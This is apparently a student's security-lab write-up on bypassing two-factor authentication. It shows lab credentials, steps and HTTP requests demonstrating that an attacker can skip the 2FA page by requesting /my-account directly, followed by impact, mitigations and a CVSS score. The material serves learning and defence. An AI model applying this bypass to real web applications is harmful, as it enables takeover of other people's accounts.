# 2FA Simple Bypass

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application implements two-factor authentication (2FA) as part of its login process. However, the access control mechanism does not properly enforce completion of the second authentication step before granting access to protected resources.

After submitting valid credentials, users are redirected to a verification page where they are expected to enter a 2FA code. Due to improper authorization checks, an attacker can directly browse to authenticated endpoints without completing the verification process.

In this lab, the vulnerability is exploited to gain access to Carlos's account without providing the required 2FA verification code.

---

![alt text](image-1.png)


## Steps to Exploit

1. Log in using your own credentials:

```text
Username: wiener
Password: peter
```

2. Complete the normal login process.
3. Access the email client and retrieve the 2FA code.
4. Successfully access the account page.
5. Observe the account page URL:

```text
/my-account
```

6. Log out.
7. Log in using the victim's credentials:

```text
Username: carlos
Password: montoya
```

8. After submitting the credentials, the application redirects to the 2FA verification page.
9. Do not enter the verification code.
10. Manually modify the URL in the browser to:

```text
/my-account
```

11. Load the page.
12. Observe that access to Carlos's account is granted without completing 2FA.
13. The lab is solved successfully.

---

## Proof of Concept

### Victim Login

```http
POST /login HTTP/1.1

username=carlos&password=montoya
```

### Application Response

```http
302 Found
Location: /login2
```

The application requests a 2FA verification code.

---

### Bypass Request

```http
GET /my-account HTTP/1.1
```

### Result

```text
Carlos's account page is displayed.
```

The application grants access despite the absence of successful 2FA verification.

---

## Impact

- Bypass of two-factor authentication protections.
- Unauthorized access to user accounts.
- Increased likelihood of account takeover.
- Reduced effectiveness of multi-factor authentication controls.
- Exposure of sensitive account information.
- Potential abuse of authenticated functionality.

---

## Mitigation / Remediation

1. Enforce completion of the 2FA process before creating a fully authenticated session.
2. Validate authentication state on every protected endpoint.
3. Use separate session states for pre-authenticated and fully authenticated users.
4. Restrict access to sensitive resources until 2FA verification succeeds.
5. Perform server-side authorization checks for all account-related pages.
6. Conduct regular security reviews of authentication workflows.
7. Implement comprehensive access-control testing.

---

## CVSS Score

**CVSS v3.1 Score: 8.1 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple URL manipulation)

**Privileges Required:** None (Only valid credentials are required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Unauthorized access to account data)

**Integrity Impact:** High (Attacker can act as the victim user)

**Availability Impact:** None (No service disruption observed)

---

## Conclusion

The application's two-factor authentication implementation is vulnerable to a simple bypass because protected resources do not verify whether the second authentication step has been completed. An attacker with valid credentials can directly access authenticated endpoints and bypass the intended security control. Proper session management and authorization checks are required to ensure that 2FA is fully enforced.
